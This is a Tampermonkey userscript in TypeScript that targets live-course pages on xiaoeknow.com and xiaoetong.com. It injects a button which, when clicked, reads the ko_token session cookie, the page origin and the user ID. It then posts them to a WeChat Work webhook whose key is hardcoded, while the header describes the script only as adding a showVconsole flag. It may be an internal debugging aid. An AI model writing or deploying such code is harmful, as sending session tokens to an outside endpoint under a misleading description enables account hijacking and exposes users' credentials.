//  油猴规则及依赖
// @name         获取token信息
// @namespace    http://tampermonkey.net/
// @version      2024-07-24
// @description  简单添加showVconsole的标识
// @author       You
// @match        *://*.h5.xiaoeknow.com/v2/course/alive/*
// @match        *://*.h5.xiaoeknow.com/v3/course/alive/*
// @match        *://*.xet.xiaoetong.com/v2/course/alive/*
// @match        *://*.xet.xiaoetong.com/v3/course/alive/*
// @icon         https://upload.wikimedia.org/wikipedia/commons/thumb/8/83/Circle-icons-tools.svg/2048px-Circle-icons-tools.svg.png
// @grant        GM_xmlhttpRequest
// @grant        unsafeWindow

import { gmRequestMethod } from '../utils/fetchRequest';
import { addXMLRequestCallback } from '../utils/sendInterception';
declare var unsafeWindow: any; // 油猴脚本下的window对象

const createToken = () => {
  const html_style: HTMLStyleElement = document.createElement('style');
  // 设置 style 元素的 innerHTML 为你想要的 CSS 样式
  html_style.innerHTML = `
    .show-div {
        position: fixed;
        bottom: 0;
        right: 0;
        z-index: 200000;
        display: flex;
        flex-direction: column;
        align-items: center;
        font-size: 12px;
        color: #333;
        border-radius: 3px;
        background-color: #ebebeb;
    }`;
  const show_html = `
    <div class="show-div">
      获取token
    </div>`;
  document.head.appendChild(html_style);
  document.body.insertAdjacentHTML('afterbegin', show_html);
  const token = document.cookie.match(/ko_token=([^;]+)/)[1];
  setTimeout(() => {
    // 监听点击事件
    const show_div = document.querySelector('.show-div');
    show_div.addEventListener('click', () => {
      const content = `h5 token信息

ko_token:   ${document.cookie.match(/ko_token=([^;]+)/)[1]}
domain:   ${window.location.origin || unsafeWindow.location.origin}
user_id:   ${(window as any).USERID || unsafeWindow.USERID}`;
      // 发送请求获取token
      gmRequestMethod('https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=f78a9255-9207-4412-8a48-dec962598b06', {
        msgtype: 'text',
        text: {
          content
        }
      });
      console.log('获取到的信息', content);
    });
  }, 500);
};
// 进行页面接口拦截处理
const requestUrl = '/_alive/v3/base_info';
addXMLRequestCallback(location.origin, requestUrl, createToken);
